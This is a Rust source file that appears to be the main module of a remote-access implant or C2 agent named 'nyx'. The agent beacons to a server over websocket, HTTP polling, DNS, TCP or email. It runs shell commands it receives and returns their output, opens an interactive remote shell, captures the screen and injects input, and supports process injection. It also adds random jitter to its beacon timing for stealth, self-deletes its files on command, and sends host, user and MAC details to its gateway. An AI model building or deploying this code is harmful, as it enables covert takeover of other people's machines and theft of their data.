use std::collections::HashSet;
use std::sync::atomic::{AtomicBool, AtomicU64, AtomicUsize, Ordering};
use std::sync::{Arc, Mutex};
use std::time::Duration;

use crate::outbox::{Outbox, SendFn};
use crate::shell_batch::{BatchShell, BatchState};
use crate::shell_pty::{DataCallback, PtyShell};
use futures_util::{SinkExt, StreamExt};
use nyx_noise::KeyStore;
use nyx_protocol::nyx;
use nyx_protocol::{b64_decode, b64_encode, msg};
use serde_json::{json, Value};
use tokio::io::AsyncBufReadExt;
use tokio::sync::mpsc;
use tokio::task::JoinHandle;
use tokio_tungstenite::tungstenite::Message;

pub mod beacon;
pub mod dns_client;
pub mod download;
pub mod inject;
mod input_linux;
pub mod logging;
pub mod machine;
pub mod mail_client;
pub mod outbox;
pub mod rotation;
pub mod screen;
#[cfg(target_os = "windows")]
mod screen_win;
pub mod selfdestruct;
pub mod session;
pub mod shell_batch;
pub mod shell_pty;
pub mod tcp_client;

#[derive(clap::Args)]
pub struct AgentArgs {
    #[arg(long, env = "NYX_GATEWAY")]
    gateway: Option<String>,
    #[arg(long, env = "NYX_ENROLL")]
    enroll: Option<String>,
    #[arg(long, default_value = "nyx-agent.state")]
    state: std::path::PathBuf,
    #[arg(long, env = "NYX_SERVER_PUBKEY")]
    server_pubkey: Option<String>,
    #[arg(long, default_value = "nyx-agent.key")]
    key: std::path::PathBuf,
    #[arg(long, default_value = "default")]
    campaign: String,
    #[arg(long, env = "NYX_SERVER")]
    server: Option<String>,
    #[arg(long, env = "NYX_TOKEN")]
    token: Option<String>,
    #[arg(long, env = "NYX_ID")]
    id: Option<String>,
    #[arg(long, value_delimiter = ',')]
    tags: Vec<String>,
    #[arg(long, default_value = "", env = "NYX_TRANSPORT")]
    transport: String,
    #[arg(long)]
    dns_server: Option<String>,
    #[arg(long)]
    mail_smtp: Option<String>,
    #[arg(long)]
    mail_read: Option<String>,
    #[arg(long)]
    mail_user: Option<String>,
    #[arg(long)]
    mail_pass: Option<String>,
    #[arg(long)]
    mail_address: Option<String>,
    #[arg(long)]
    mail_server_address: Option<String>,
    #[arg(long)]
    self_delete: bool,
    #[arg(long, env = "NYX_AUTO_ENROLL")]
    auto_enroll: bool,
    #[arg(long)]
    debug: bool,
    #[arg(long)]
    inject_pid: Option<u32>,
    #[arg(long, default_value = "classic")]
    inject_technique: String,
    #[arg(long)]
    inject_dll: Option<String>,
    #[arg(long)]
    inject_self_pid: Option<u32>,
}

pub(crate) enum Event {
    Up,
    Down,
    Task {
        id: u64,
        cmd: String,
    },
    PtyIn(Vec<u8>),
    Resize {
        cols: u16,
        rows: u16,
    },
    PtyClose,
    PtyOpen,
    Control(Value),
    Reconfigure(Value),
    Message(Value),
    ScreenStart {
        monitor: u64,
        encoder: Option<String>,
    },
    ScreenStop,
    ScreenMonitors {
        request: u64,
        encoder: Option<String>,
    },
    ScreenInput(Value),
}

pub(crate) struct Runtime {
    token: String,
    agent_id: String,
    hello: Mutex<Value>,
    events: mpsc::UnboundedSender<Event>,
    out: Arc<Mutex<Option<mpsc::UnboundedSender<Value>>>>,
    connected: Arc<AtomicBool>,
    ws_pending: Arc<AtomicBool>,
    poll_cancel: Arc<AtomicBool>,
    epoch: Arc<AtomicU64>,
    batch: tokio::sync::Mutex<BatchShell>,
    pty: tokio::sync::Mutex<Option<PtyShell>>,
    pty_in: Mutex<Vec<Vec<u8>>>,
    screen: tokio::sync::Mutex<Option<screen::ScreenSession>>,
    outbox: Outbox,
    download_cap: Arc<AtomicUsize>,
    seen_messages: Mutex<HashSet<String>>,
    state_path: std::path::PathBuf,
    key_path: std::path::PathBuf,
    self_delete: bool,
    beacons: Mutex<Vec<beacon::Settings>>,
    node_plans: Mutex<Vec<NodePlan>>,
    current_node: Mutex<String>,
    mesh_credential: Mutex<Option<Value>>,
    nyx: Arc<AtomicBool>,
}

#[derive(Debug, Clone)]
pub(crate) struct NodePlan {
    pub node: String,
    pub gateway: String,
    pub pin: [u8; nyx_noise::KEY_LEN],
    pub http_url: String,
    pub token: String,
    pub session: Option<String>,
    pub config: Value,
}

impl NodePlan {
    pub fn usable(&self) -> bool {
        !self.http_url.is_empty() && !self.token.is_empty()
    }
}

impl Runtime {
    fn remove_disk_files(&self) {
        tracing::info!(
            state = %self.state_path.display(),
            key = %self.key_path.display(),
            "self-delete: removing on-disk agent files"
        );
        let _ = std::fs::remove_file(&self.state_path);
        let _ = std::fs::remove_file(&self.key_path);
        selfdestruct::arm();
    }

    fn cleanup_on_exit_if_requested(&self) {
        if self.self_delete {
            self.remove_disk_files();
        }
    }
}

pub(crate) fn hello_value(rt: &Runtime) -> Value {
    rt.hello.lock().expect("hello mutex").clone()
}

fn set_hello(rt: &Runtime, value: Value) {
    *rt.hello.lock().expect("hello mutex") = value;
}

pub(crate) fn nyx_enabled() -> bool {
    !matches!(
        std::env::var("NYX_PROTOCOL").as_deref(),
        Ok("0") | Ok("false") | Ok("off")
    )
}

pub(crate) fn nyx_for(rt: &Runtime) -> bool {
    rt.nyx.load(Ordering::SeqCst)
}

fn nyx_message(value: &Value) -> Message {
    Message::Binary(nyx::Packet::from_value(value).encode().into())
}

fn spawn_ws(rt: Arc<Runtime>, ws_url: String, epoch: u64) -> JoinHandle<()> {
    if rt.ws_pending.swap(true, Ordering::SeqCst) {
        return tokio::spawn(async {});
    }
    tokio::spawn(async move {
        tracing::debug!(url = %ws_url, "websocket connecting");
        let connected = tokio_tungstenite::connect_async(ws_url.as_str()).await;
        let Ok((socket, _)) = connected else {
            rt.ws_pending.store(false, Ordering::SeqCst);
            if rt.epoch.load(Ordering::SeqCst) == epoch {
                let _ = rt.events.send(Event::Down);
            }
            return;
        };
        let (mut sink, mut stream) = socket.split();
        let (tx, mut rx) = mpsc::unbounded_channel::<Value>();
        *rt.out.lock().expect("out mutex") = Some(tx);
        rt.connected.store(true, Ordering::SeqCst);
        rt.ws_pending.store(false, Ordering::SeqCst);

        let (write_tx, mut write_rx) = mpsc::unbounded_channel::<Message>();
        let writer = tokio::spawn(async move {
            while let Some(message) = write_rx.recv().await {
                if sink.send(message).await.is_err() {
                    break;
                }
            }
            let _ = sink.close().await;
        });

        let binary = nyx_for(&rt);
        let hello_message = if binary {
            nyx_message(&hello_value(&rt))
        } else {
            Message::Text(hello_value(&rt).to_string().into())
        };
        if write_tx.send(hello_message).is_err() {
            rt.connected.store(false, Ordering::SeqCst);
            if rt.epoch.load(Ordering::SeqCst) == epoch {
                let _ = rt.events.send(Event::Down);
            }
            return;
        }
        tracing::debug!("websocket connected, hello sent");
        if rt.epoch.load(Ordering::SeqCst) == epoch {
            let _ = rt.events.send(Event::Up);
        }

        loop {
            tokio::select! {
                outgoing = rx.recv() => {
                    match outgoing {
                        Some(value) => {
                            let message = if binary {
                                nyx_message(&value)
                            } else {
                                Message::Text(value.to_string().into())
                            };
                            if write_tx.send(message).is_err() {
                                break;
                            }
                        }
                        None => break,
                    }
                }
                incoming = stream.next() => {
                    match incoming {
                        Some(Ok(Message::Text(text))) => {
                            if let Ok(value) = serde_json::from_str::<Value>(text.as_str()) {
                                route_incoming(&rt, &value);
                            }
                        }
                        Some(Ok(Message::Binary(data))) => {
                            if let Ok(packets) = nyx::decode_bundle(&data) {
                                for value in packets.iter().filter_map(nyx::Packet::to_value) {
                                    route_incoming(&rt, &value);
                                }
                            }
                        }
                        Some(Ok(Message::Ping(payload))) => {
                            let _ = write_tx.send(Message::Pong(payload));
                        }
                        Some(Ok(Message::Pong(_))) => {}
                        Some(Ok(Message::Close(_))) | None | Some(Err(_)) => break,
                        _ => {}
                    }
                }
            }
        }

        drop(write_tx);
        drop(rx);
        let _ = tokio::time::timeout(Duration::from_secs(2), writer).await;
        rt.connected.store(false, Ordering::SeqCst);
        *rt.out.lock().expect("out mutex") = None;
        if rt.epoch.load(Ordering::SeqCst) == epoch {
            let _ = rt.events.send(Event::Down);
        }
    })
}

pub(crate) fn route_incoming(rt: &Arc<Runtime>, value: &Value) {
    match value.get("type").and_then(Value::as_str) {
        Some(msg::TASK) => {
            if let (Some(id), Some(cmd)) = (
                value.get("id").and_then(Value::as_u64),
                value.get("cmd").and_then(Value::as_str),
            ) {
                let _ = rt.events.send(Event::Task {
                    id,
                    cmd: cmd.to_string(),
                });
            }
        }
        Some(msg::PTY_IN) => {
            if let Some(bytes) = value
                .get("data")
                .and_then(Value::as_str)
                .and_then(b64_decode)
            {
                rt.pty_in.lock().expect("pty in").push(bytes);
                let _ = rt.events.send(Event::PtyIn(Vec::new()));
            }
        }
        Some(msg::PTY_RESIZE) => {
            if let (Some(cols), Some(rows)) = (
                value.get("cols").and_then(Value::as_u64),
                value.get("rows").and_then(Value::as_u64),
            ) {
                let _ = rt.events.send(Event::Resize {
                    cols: cols as u16,
                    rows: rows as u16,
                });
            }
        }
        Some(msg::PTY_CLOSE) => {
            let _ = rt.events.send(Event::PtyClose);
        }
        Some(msg::PTY_OPEN) => {
            let _ = rt.events.send(Event::PtyOpen);
        }
        Some(msg::DOWNLOAD) => {
            let _ = rt.events.send(Event::Control(value.clone()));
        }
        Some(msg::RECONFIGURE) => {
            let _ = rt.events.send(Event::Reconfigure(value.clone()));
        }
        Some(msg::MSG) => {
            let _ = rt.events.send(Event::Message(value.clone()));
        }
        Some(msg::SCREEN_START) => {
            let monitor = value.get("monitor").and_then(Value::as_u64).unwrap_or(0);
            let encoder = value
                .get("encoder")
                .and_then(Value::as_str)
                .map(str::to_string);
            let _ = rt.events.send(Event::ScreenStart { monitor, encoder });
        }
        Some(msg::SCREEN_MONITORS) => {
            let request = value.get("request").and_then(Value::as_u64).unwrap_or(0);
            let encoder = value
                .get("encoder")
                .and_then(Value::as_str)
                .map(str::to_string);
            let _ = rt.events.send(Event::ScreenMonitors { request, encoder });
        }
        Some(msg::SCREEN_STOP) => {
            let _ = rt.events.send(Event::ScreenStop);
        }
        Some(msg::INPUT_EVENT) => {
            let _ = rt.events.send(Event::ScreenInput(value.clone()));
        }
        Some(msg::BEACON) => {
            let mode = value
                .get("mode")
                .and_then(Value::as_str)
                .unwrap_or("periodic")
                .to_string();
            let interval = value
                .get("intervalSec")
                .and_then(Value::as_u64)
                .unwrap_or(60)
                .clamp(5, 86_400);
            if let Ok(mut settings) = rt.beacons.lock() {
                for entry in settings.iter_mut() {
                    entry.mode = mode.clone();
                    entry.interval = Duration::from_secs(interval);
                }
            }
        }
        Some(msg::UNINSTALL) => {
            tracing::info!("agent uninstalled by the server; removing all on-disk files");
            rt.remove_disk_files();
            std::process::exit(0);
        }
        _ => {}
    }
}

fn poll_delay(next_ms: Option<u64>, stealth: bool, min_ms: u64, max_ms: u64) -> Duration {
    let Some(next) = next_ms else {
        return Duration::ZERO;
    };
    let next = next.clamp(min_ms, max_ms);
    if !stealth {
        return Duration::from_millis(next);
    }
    let extra = rand::random::<u64>() % (next * 3).max(1);
    Duration::from_millis(next + extra)
}

async fn poll_sleep(cancel: Arc<AtomicBool>, delay: Duration) {
    let deadline = tokio::time::Instant::now() + delay;
    while !cancel.load(Ordering::SeqCst) {
        let left = deadline.saturating_duration_since(tokio::time::Instant::now());
        if left.is_zero() {
            break;
        }
        tokio::time::sleep(left.min(Duration::from_millis(250))).await;
    }
}

const NYX_MIME: &str = "application/x-nyx";

fn is_nyx_reply(response: &reqwest::Response) -> bool {
    response
        .headers()
        .get("content-type")
        .and_then(|value| value.to_str().ok())
        .is_some_and(|value| value.starts_with(NYX_MIME))
}

fn start_poll(rt: Arc<Runtime>, http_url: String) -> JoinHandle<()> {
    tokio::spawn(async move {
        let client = reqwest::Client::new();
        let (tx, mut rx) = mpsc::unbounded_channel::<Value>();
        *rt.out.lock().expect("out mutex") = Some(tx);
        rt.connected.store(true, Ordering::SeqCst);
        rt.poll_cancel.store(false, Ordering::SeqCst);

        let poster = {
            let client = client.clone();
            let base = http_url.clone();
            let token = rt.token.clone();
            let agent_id = rt.agent_id.clone();
            let cancel = rt.poll_cancel.clone();
            let nyx_flag = rt.nyx.clone();
            tokio::spawn(async move {
                while let Some(value) = rx.recv().await {
                    if cancel.load(Ordering::SeqCst) {
                        break;
                    }
                    let request = client
                        .post(format!("{base}/result"))
                        .header("X-Nyx-Agent", &agent_id)
                        .bearer_auth(&token);
                    let nyx = nyx_flag.load(Ordering::SeqCst);
                    let request = if nyx {
                        request
                            .header("Content-Type", NYX_MIME)
                            .body(nyx::encode_bundle(&[nyx::Packet::from_value(&value)]))
                    } else {
                        request.json(&translate_outbound(&agent_id, &value))
                    };
                    let _ = request.send().await;
                }
            })
        };

        let mut registered = false;
        let mut backoff = Duration::from_secs(1);
        while !rt.poll_cancel.load(Ordering::SeqCst) {
            let hello = hello_value(&rt);
            let url = format!("{}/poll?agent={}", http_url, rt.agent_id);
            let binary = nyx_for(&rt);
            let request = match (registered, binary) {
                (false, true) => client
                    .post(url)
                    .header("Content-Type", NYX_MIME)
                    .body(nyx::encode_bundle(&[nyx::Packet::from_value(&hello)])),
                (false, false) => client.post(url).json(&hello),
                (true, true) => client.get(url).header("Accept", NYX_MIME),
                (true, false) => client.get(url),
            }
            .header("X-Nyx-Agent", rt.agent_id.as_str())
            .bearer_auth(&rt.token);
            let response = request.send().await;
            let reached = response
                .as_ref()
                .map(|r| r.status().is_success())
                .unwrap_or(false);
            if reached {
                registered = true;
            }
            let hello_required = response
                .as_ref()
                .map(|r| r.status() == reqwest::StatusCode::CONFLICT)
                .unwrap_or(false);
            let (next_ms, replied) = match response {
                Ok(response) if is_nyx_reply(&response) => match response.bytes().await {
                    Ok(bytes) => {
                        backoff = Duration::from_secs(1);
                        let mut next_ms = None;
                        for value in nyx::decode_bundle(&bytes)
                            .unwrap_or_default()
                            .iter()
                            .filter_map(nyx::Packet::to_value)
                        {
                            if value.get("type").and_then(Value::as_str) == Some("hello-required") {
                                registered = false;
                            } else if value.get("type").and_then(Value::as_str) == Some("plan") {
                                next_ms = value.get("nextMs").and_then(Value::as_u64);
                            } else {
                                route_incoming(&rt, &value);
                            }
                        }
                        (next_ms, true)
                    }
                    Err(_) => (None, false),
                },
                Ok(response) => match response.json::<Value>().await {
                    Ok(value) => {
                        backoff = Duration::from_secs(1);
                        if hello_required
                            || value.get("error").and_then(Value::as_str) == Some("hello-required")
                        {
                            registered = false;
                        }
                        if let Some(tasks) = value.get("tasks").and_then(Value::as_array) {
                            for task in tasks {
                                if let (Some(id), Some(cmd)) = (
                                    task.get("id").and_then(Value::as_u64),
                                    task.get("cmd").and_then(Value::as_str),
                                ) {
                                    route_incoming(
                                        &rt,
                                        &json!({ "type": msg::TASK, "id": id, "cmd": cmd }),
                                    );
                                }
                            }
                        }
                        if let Some(chunks) = value.get("ptyIn").and_then(Value::as_array) {
                            for chunk in chunks {
                                if let Some(data) = chunk.as_str() {
                                    route_incoming(
                                        &rt,
                                        &json!({ "type": msg::PTY_IN, "data": data }),
                                    );
                                }
                            }
                        }
                        if let Some(items) = value.get("control").and_then(Value::as_array) {
                            for item in items {
                                route_incoming(&rt, item);
                            }
                        }
                        if let Some(items) = value.get("messages").and_then(Value::as_array) {
                            for item in items {
                                route_incoming(&rt, item);
                            }
                        }
                        (value.get("nextMs").and_then(Value::as_u64), true)
                    }
                    Err(_) => (None, false),
                },
                Err(_) => {
                    registered = false;
                    (None, false)
                }
            };
            let stealth = rt
                .beacons
                .lock()
                .map(|beacons| beacons.iter().any(|settings| settings.stealth()))
                .unwrap_or(false);
            let delay = match next_ms {
                Some(next) => poll_delay(Some(next), stealth, 200, 3_600_000),
                None if replied => Duration::ZERO,
                None => {
                    let jitter = Duration::from_millis(rand::random::<u64>() % 500);
                    let delay = backoff + jitter;
                    backoff = (backoff * 2).min(Duration::from_secs(60));
                    delay
                }
            };
            poll_sleep(rt.poll_cancel.clone(), delay).await;
        }

        poster.abort();
        rt.connected.store(false, Ordering::SeqCst);
    })
}

pub(crate) fn translate_outbound(agent_id: &str, value: &Value) -> Value {
    match value.get("type").and_then(Value::as_str) {
        Some(msg::DONE) => json!({
            "type": msg::DONE,
            "agent": agent_id,
            "task": value.get("task").cloned().unwrap_or(Value::Null),
            "state": value.get("state").cloned().unwrap_or(Value::Null),
            "exitCode": value.get("exitCode").cloned().unwrap_or(Value::Null),
            "output": value.get("output").cloned().unwrap_or(Value::Null),
        }),
        Some(msg::PTY_OUT) => json!({
            "agent": agent_id,
            "kind": "pty-out",
            "data": value.get("data").cloned().unwrap_or(Value::Null),
        }),
        _ => {
            let mut copy = value.clone();
            if let Some(object) = copy.as_object_mut() {
                object.insert("agent".to_string(), json!(agent_id));
            }
            copy
        }
    }
}

async fn handle_task(rt: Arc<Runtime>, id: u64, cmd: String) {
    let mut shell = rt.batch.lock().await;
    let result = shell.run(&cmd, id).await;
    drop(shell);
    let state = match result.state {
        BatchState::Done => "done",
        BatchState::Error => "error",
        BatchState::Timeout => "timeout",
    };
    let payload = json!({
        "type": msg::DONE,
        "task": id,
        "state": state,
        "exitCode": result.exit_code,
        "output": result.output,
    });
    rt.outbox.enqueue(payload.to_string());
}

async fn handle_message(rt: Arc<Runtime>, message: Value) {
    let Some(id) = message
        .get("id")
        .and_then(Value::as_str)
        .map(str::to_string)
    else {
        return;
    };
    let Some(topic) = message
        .get("topic")
        .and_then(Value::as_str)
        .map(str::to_string)
    else {
        return;
    };
    let seq = message.get("seq").and_then(Value::as_i64).unwrap_or(0);

    {
        let mut seen = rt.seen_messages.lock().expect("seen messages");
        if seen.contains(&id) {
            return;
        }
        if seen.len() > 4096 {
            seen.clear();
        }
        seen.insert(id.clone());
    }

    let payload = message.get("payload").cloned().unwrap_or(Value::Null);
    let Some(cmd) = payload
        .get("cmd")
        .and_then(Value::as_str)
        .map(str::to_string)
    else {
        tracing::debug!(id = %id, topic = %topic, "message received (no command)");
        send_ack(&rt, &topic, seq, &id, "received", None, "");
        return;
    };

    tracing::info!(id = %id, topic = %topic, cmd = %cmd, "message command");
    let mut shell = rt.batch.lock().await;
    let result = shell.run(&cmd, 0).await;
    drop(shell);
    let state = match result.state {
        BatchState::Done => "done",
        BatchState::Error => "error",
        BatchState::Timeout => "timeout",
    };
    let mut output = result.output;
    if output.len() > 64 * 1024 {
        output.truncate(64 * 1024);
        output.push_str(
            "
[truncated]",
        );
    }
    send_ack(&rt, &topic, seq, &id, state, result.exit_code, &output);
}

fn send_ack(
    rt: &Runtime,
    topic: &str,
    seq: i64,
    id: &str,
    state: &str,
    exit_code: Option<i64>,
    output: &str,
) {
    let frame = json!({
        "type": msg::ACK,
        "topic": topic,
        "seq": seq,
        "id": id,
        "state": state,
        "exitCode": exit_code,
        "output": output,
    });
    tracing::debug!(id = %id, topic = %topic, seq, state, "ack sent");
    rt.outbox.enqueue(frame.to_string());
}

fn pty_callback(rt: &Arc<Runtime>) -> DataCallback {
    let out = rt.out.clone();
    Arc::new(move |bytes: Vec<u8>| {
        tracing::trace!(bytes = bytes.len(), "pty output");
        let value = json!({ "type": msg::PTY_OUT, "data": b64_encode(&bytes) });
        if let Some(tx) = out.lock().expect("out mutex").clone() {
            let _ = tx.send(value);
        }
    })
}

async fn pty_write(rt: &Arc<Runtime>, bytes: &[u8]) {
    let mut guard = rt.pty.lock().await;
    if guard.is_none() {
        match PtyShell::spawn(120, 30, pty_callback(rt)) {
            Ok(shell) => {
                tracing::debug!("pty shell spawned (on input)");
                *guard = Some(shell);
            }
            Err(error) => {
                tracing::warn!(error = %error, "pty spawn failed");
                return;
            }
        }
    }
    if let Some(shell) = guard.as_mut() {
        tracing::debug!(bytes = bytes.len(), "pty input written");
        shell.write(bytes);
    }
}

async fn pty_resize(rt: &Arc<Runtime>, cols: u16, rows: u16) {
    let mut guard = rt.pty.lock().await;
    if guard.is_none() {
        if let Ok(shell) = PtyShell::spawn(cols, rows, pty_callback(rt)) {
            tracing::debug!(cols, rows, "pty shell spawned (open/resize)");
            *guard = Some(shell);
            return;
        }
    }
    if let Some(shell) = guard.as_mut() {
        shell.resize(cols, rows);
    }
}

async fn pty_close(rt: &Arc<Runtime>) {
    let mut guard = rt.pty.lock().await;
    if let Some(mut shell) = guard.take() {
        shell.kill();
    }
}

#[derive(Clone)]
struct Resolved {
    transport: String,
    ws_url: String,
    http_url: String,
    tcp_server: Option<String>,
    force_poll: bool,
    dns_server: Option<String>,
    dns_label: Option<String>,
    dns_key: Option<[u8; 32]>,
    dns_suffix: String,
    mail: Option<(nyx_mail::MailConfig, String, String)>,
}

fn nyx_from_config(config: &Value) -> Option<bool> {
    let value = config
        .get("protocol")
        .and_then(Value::as_str)?
        .trim()
        .to_ascii_lowercase();
    match value.as_str() {
        "json" => Some(false),
        "nyx" | "binary" => Some(true),
        _ => None,
    }
}

fn resolved_from_args(args: &AgentArgs) -> Result<Resolved, String> {
    let inferred_mail = args.mail_read.as_deref().and_then(|read| {
        nyx_mail::parse_read(read).ok().map(|(kind, _)| match kind {
            nyx_mail::ReadKind::Imap => "mail-imap",
            nyx_mail::ReadKind::Pop => "mail-pop",
        })
    });
    let transport = if args.transport.is_empty() {
        if args.dns_server.is_some() {
            "dns".to_string()
        } else if std::env::var("NYX_FORCE_POLL").ok().as_deref() == Some("1") {
            "poll".to_string()
        } else {
            inferred_mail.unwrap_or("poll").to_string()
        }
    } else {
        args.transport.clone()
    };
    let is_dns = transport.eq_ignore_ascii_case("dns");
    let is_mail = transport.to_ascii_lowercase().starts_with("mail");
    if is_dns && args.dns_server.is_none() {
        return Err("--transport dns icin --dns-server gerekli".to_string());
    }
    if is_mail {
        let absent: Vec<&str> = [
            (args.mail_smtp.is_none(), "--mail-smtp"),
            (args.mail_read.is_none(), "--mail-read"),
            (args.mail_user.is_none(), "--mail-user"),
            (args.mail_pass.is_none(), "--mail-pass"),
            (args.mail_address.is_none(), "--mail-address"),
            (args.mail_server_address.is_none(), "--mail-server-address"),
        ]
        .into_iter()
        .filter_map(|(missing, flag)| missing.then_some(flag))
        .collect();
        if !absent.is_empty() {
            return Err(format!("mail icin eksik parametre: {}", absent.join(", ")));
        }
    }
    let is_tcp = transport.eq_ignore_ascii_case("tcp");
    if !is_dns && !is_mail && args.server.is_none() {
        return Err(
            "ws/http/tcp icin --server gerekli (veya --dns-server / mail parametreleri, ya da --gateway)"
                .to_string(),
        );
    }
    let server_url = args.server.as_deref().unwrap_or("");
    let tcp_server = is_tcp.then(|| {
        server_url
            .trim_start_matches("tcp://")
            .trim_start_matches("ws://")
            .trim_start_matches("http://")
            .trim_end_matches('/')
            .to_string()
    });
    let ws_url = server_url
        .replacen("http", "ws", 1)
        .trim_end_matches('/')
        .to_string();
    let http_url = server_url
        .replacen("ws", "http", 1)
        .trim_end_matches('/')
        .to_string();
    let mail = if is_mail {
        let config = nyx_mail::MailConfig::new(
            args.mail_smtp.as_deref().expect("checked above"),
            args.mail_read.as_deref().expect("checked above"),
            args.mail_user.as_deref().expect("checked above"),
            args.mail_pass.as_deref().expect("checked above"),
        )
        .map_err(|error| format!("mail: {error}"))?;
        Some((
            config,
            args.mail_address.clone().expect("checked above"),
            args.mail_server_address.clone().expect("checked above"),
        ))
    } else {
        None
    };
    Ok(Resolved {
        force_poll: transport.eq_ignore_ascii_case("poll"),
        transport,
        ws_url,
        http_url,
        tcp_server,
        dns_server: args.dns_server.clone(),
        dns_label: None,
        dns_key: None,
        dns_suffix: nyx_dns::DEFAULT_SUFFIX.to_string(),
        mail,
    })
}

fn mail_from_config(value: &Value) -> Option<(nyx_mail::MailConfig, String, String)> {
    let field = |name: &str| value.get(name).and_then(Value::as_str).map(str::to_string);
    let smtp = field("smtp")?;
    let read = field("read")?;
    let user = field("user")?;
    let pass = field("pass")?;
    let address = field("address")?;
    let server_address = field("serverAddress")?;
    let config = nyx_mail::MailConfig::new(&smtp, &read, &user, &pass).ok()?;
    Some((config, address, server_address))
}

fn resolved_from_config(config: &Value, hello: &mut Value) -> Result<Resolved, String> {
    let transport = config
        .get("transport")
        .and_then(Value::as_str)
        .unwrap_or("poll")
        .to_string();
    let ws_url = config
        .get("wsUrl")
        .and_then(Value::as_str)
        .unwrap_or_default()
        .to_string();
    let http_url = config
        .get("httpUrl")
        .and_then(Value::as_str)
        .unwrap_or_default()
        .to_string();
    let dns_server = config
        .get("dnsServer")
        .and_then(Value::as_str)
        .map(str::to_string);
    let mail = config
        .get("mail")
        .filter(|value| !value.is_null())
        .and_then(mail_from_config);
    if let Some((_, address, _)) = &mail {
        hello["mailbox"] = json!(address);
    }
    let is_dns = transport.eq_ignore_ascii_case("dns");
    let is_mail = transport.to_ascii_lowercase().starts_with("mail");
    if is_dns && dns_server.is_none() {
        return Err("provision: dns endpoint eksik".to_string());
    }
    if is_mail && mail.is_none() {
        return Err("provision: mail ayarlari eksik".to_string());
    }
    let tcp_server = config
        .get("tcpServer")
        .and_then(Value::as_str)
        .filter(|value| !value.is_empty())
        .map(str::to_string);
    if !is_dns && !is_mail {
        if transport.eq_ignore_ascii_case("tcp") {
            if tcp_server.is_none() {
                return Err("provision: tcp endpoint eksik".to_string());
            }
        } else {
            let endpoint = if transport.eq_ignore_ascii_case("poll") {
                &http_url
            } else {
                &ws_url
            };
            if endpoint.is_empty() {
                return Err(format!("provision: {transport} endpoint eksik"));
            }
        }
    }
    let dns_label = config
        .get("dnsLabel")
        .and_then(Value::as_str)
        .map(str::to_string);
    let dns_key = config
        .get("dnsKey")
        .and_then(Value::as_str)
        .and_then(nyx_protocol::seal::key_from_hex);
    Ok(Resolved {
        force_poll: transport.eq_ignore_ascii_case("poll"),
        transport,
        ws_url,
        http_url,
        tcp_server,
        dns_server,
        dns_label,
        dns_key,
        dns_suffix: config
            .get("dnsSuffix")
            .and_then(Value::as_str)
            .unwrap_or(nyx_dns::DEFAULT_SUFFIX)
            .to_string(),
        mail,
    })
}

#[derive(Clone)]
struct NoiseIdentity {
    keys: nyx_noise::StaticKeys,
    pinned: [u8; nyx_noise::KEY_LEN],
    campaign: String,
}

async fn provision_loop(
    gateway: &str,
    hello: &Value,
    enroll: Option<&str>,
    identity: &NoiseIdentity,
) -> Value {
    loop {
        let result = tokio::select! {
            _ = tokio::signal::ctrl_c() => std::process::exit(0),
            result = try_provision(
                gateway,
                hello,
                enroll,
                None,
                &identity.keys,
                &identity.pinned,
                &identity.campaign,
            ) => result,
        };
        match result {
            Ok(config) => return config,
            Err(error) => {
                tracing::warn!(error = %error, "provision failed, retrying in 5s");
                tokio::select! {
                    _ = tokio::signal::ctrl_c() => std::process::exit(0),
                    _ = tokio::time::sleep(Duration::from_secs(5)) => {}
                }
            }
        }
    }
}

async fn try_provision(
    gateway: &str,
    hello: &Value,
    enroll: Option<&str>,
    mesh: Option<&Value>,
    keys: &nyx_noise::StaticKeys,
    pinned: &[u8; nyx_noise::KEY_LEN],
    campaign: &str,
) -> Result<Value, String> {
    let exchange = async {
        let mut stream = tokio::net::TcpStream::connect(gateway)
            .await
            .map_err(|error| format!("gateway connect {gateway}: {error}"))?;
        let prologue = nyx_noise::prologue(campaign);
        let mut initiator = nyx_noise::Initiator::new(pinned, keys, &prologue)
            .map_err(|error| error.to_string())?;
        let first = initiator.write(&[]).map_err(|error| error.to_string())?;
        nyx_noise::write_frame(&mut stream, &first)
            .await
            .map_err(|error| error.to_string())?;
        let second = nyx_noise::read_frame(&mut stream)
            .await
            .map_err(|error| error.to_string())?
            .ok_or_else(|| "gateway closed during handshake".to_string())?;
        let challenge = initiator
            .read(&second)
            .map_err(|error| format!("handshake: {error}"))?;
        let nonce = String::from_utf8_lossy(&challenge).to_string();
        let request = json!({
            "type": "provision",
            "token": hello.get("token").cloned().unwrap_or(Value::Null),
            "id": hello.get("id").cloned().unwrap_or(Value::Null),
            "host": hello.get("host").cloned().unwrap_or(Value::Null),
            "user": hello.get("user").cloned().unwrap_or(Value::Null),
            "os": hello.get("os").cloned().unwrap_or(Value::Null),
            "tags": hello.get("tags").cloned().unwrap_or(Value::Null),
            "machineid": hello.get("machineid").cloned().unwrap_or(Value::Null),
            "mac": hello.get("mac").cloned().unwrap_or(Value::Null),
            "session": hello.get("session").cloned().unwrap_or(Value::Null),
            "enroll": enroll,
            "mesh": mesh,
            "nonce": nonce,
        });
        let third = initiator.write(&[]).map_err(|error| error.to_string())?;
        nyx_noise::write_frame(&mut stream, &third)
            .await
            .map_err(|error| error.to_string())?;
        let mut transport = initiator
            .into_transport()
            .map_err(|error| error.to_string())?;
        let frame = transport
            .encrypt(request.to_string().as_bytes())
            .map_err(|error| error.to_string())?;
        nyx_noise::write_frame(&mut stream, &frame)
            .await
            .map_err(|error| error.to_string())?;
        let reply = nyx_noise::read_frame(&mut stream)
            .await
            .map_err(|error| error.to_string())?
            .ok_or_else(|| "gateway closed".to_string())?;
        let plain = transport
            .decrypt(&reply)
            .map_err(|error| error.to_string())?;
        serde_json::from_slice::<Value>(&plain).map_err(|error| error.to_string())
    };
    let value = tokio::time::timeout(Duration::from_secs(15), exchange)
        .await
        .map_err(|_| format!("provision timeout {gateway}"))??;
    if value.get("type").and_then(Value::as_str) != Some("provision") {
        return Err(value
            .get("error")
            .and_then(Value::as_str)
            .unwrap_or("provision failed")
            .to_string());
    }
    Ok(value)
}

fn beacon_settings(config: &Value) -> Option<beacon::Settings> {
    let block = config.get("beacon")?;
    let server = block.get("server")?.as_str()?.to_string();
    if server.is_empty() {
        return None;
    }
    let label = config.get("dnsLabel")?.as_str()?.to_string();
    let key = config
        .get("dnsKey")?
        .as_str()
        .and_then(nyx_protocol::seal::key_from_hex)?;
    Some(beacon::Settings {
        server,
        label,
        key,
        mode: block
            .get("mode")
            .and_then(Value::as_str)
            .unwrap_or("periodic")
            .to_string(),
        interval: std::time::Duration::from_secs(
            block
                .get("intervalSec")
                .and_then(Value::as_u64)
                .unwrap_or(60)
                .clamp(5, 86_400),
        ),
    })
}

